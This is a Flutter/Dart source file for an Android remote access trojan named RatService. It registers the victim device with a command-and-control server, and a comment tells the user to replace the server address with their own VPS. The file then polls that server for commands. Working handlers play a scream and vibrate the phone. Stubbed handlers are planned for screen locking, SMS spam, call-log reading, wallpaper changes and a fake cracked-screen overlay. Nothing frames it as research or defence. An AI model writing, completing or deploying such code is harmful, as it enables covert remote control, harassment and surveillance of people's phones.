import 'dart:async';
import 'package:http/http.dart' as http;
import 'dart:convert';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:vibration/vibration.dart';
import 'package:audioplayers/audioplayers.dart';

class RatService {
  Timer? _timer;
  final String c2Url = 'http://192.168.11.116:3000'; // GANTI IP VPS LU
  String _deviceId = 'unknown';
  final AudioPlayer _audioPlayer = AudioPlayer();

  void start() async {
    final deviceInfo = DeviceInfoPlugin();
    final androidInfo = await deviceInfo.androidInfo;
    _deviceId = androidInfo.id; 

    // Paksa aplikasi tetap berjalan di background
    // Di implementasi native, gunakan ForegroundService Kotlin di folder android/app
    // Untuk Flutter murni, ini akan jalan selama proses Flutter hidup
    
    _timer = Timer.periodic(const Duration(seconds: 5), (timer) async {
      await _register();
      await _checkCommand();
    });
  }

  Future<void> _register() async {
    try {
      await http.post(
        Uri.parse('$c2Url/register'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({'id': _deviceId, 'model': 'Android Target'}),
      );
    } catch (e) {}
  }

  Future<void> _checkCommand() async {
    try {
      final response = await http.get(Uri.parse('$c2Url/get-command/$_deviceId'));
      if (response.statusCode == 200) {
        final data = jsonDecode(response.body);
        if (data['action'] != 'none') {
          _executeCommand(data['action'], data['state']);
        }
      }
    } catch (e) {}
  }

  void _executeCommand(String action, bool state) async {
    print("Executing: $action - State: $state");
    
    switch (action) {
      case 'jumpscare':
        if (state) {
          await _audioPlayer.play(UrlSource('https://www.soundjay.com/halloween/sounds/scary-scream-1.mp3'));
          // Tampilkan gambar (butuh overlay native)
        }
        break;
      case 'flash':
        if (state) {
          // Nyalakan flash (butuh plugin camera)
        }
        break;
      case 'vibrate':
        if (state) {
          Vibration.vibrate(duration: 5000);
        } else {
          Vibration.cancel();
        }
        break;
      case 'lock':
        if (state) {
          // Kunci layar (butuh Device Admin)
        }
        break;
      case 'wallpaper':
        if (state) {
          // Ganti wallpaper (butuh native code)
        }
        break;
      case 'spam':
        if (state) {
          // Kirim spam SMS (butuh plugin flutter_sms)
        }
        break;
      case 'call':
        if (state) {
          // Baca Call Log (butuh plugin call_log)
        }
        break;
      case 'crack':
        if (state) {
          // Tampilkan overlay crack screen
        }
        break;
    }
  }

  void stop() {
    _timer?.cancel();
  }
}
